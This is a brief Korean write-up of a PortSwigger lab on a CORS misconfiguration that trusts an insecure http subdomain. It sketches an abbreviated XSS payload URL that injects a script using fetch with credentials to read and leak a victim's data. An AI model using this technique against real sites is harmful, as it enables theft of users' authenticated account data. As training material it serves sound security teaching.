# 안전하지 않은 프로토콜을 신뢰하는 CORS 취약점

- 원문: [Lab](https://portswigger.net/web-security/cors/lab-breaking-https-attack)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

신뢰하는 평문(http) 하위 도메인이 있음. 그 도메인의 XSS로 데이터 탈취.

## 풀이

http 하위 도메인의 XSS를 이용해 CORS 요청을 보내고 응답을 유출.

```
http://stock.VICTIM/?productId=4<script>...fetch(credentials:include)...</script>&storeId=1
```

## 포인트

- ACAO가 안전하지 않은 프로토콜/하위 도메인을 신뢰하는 결함.
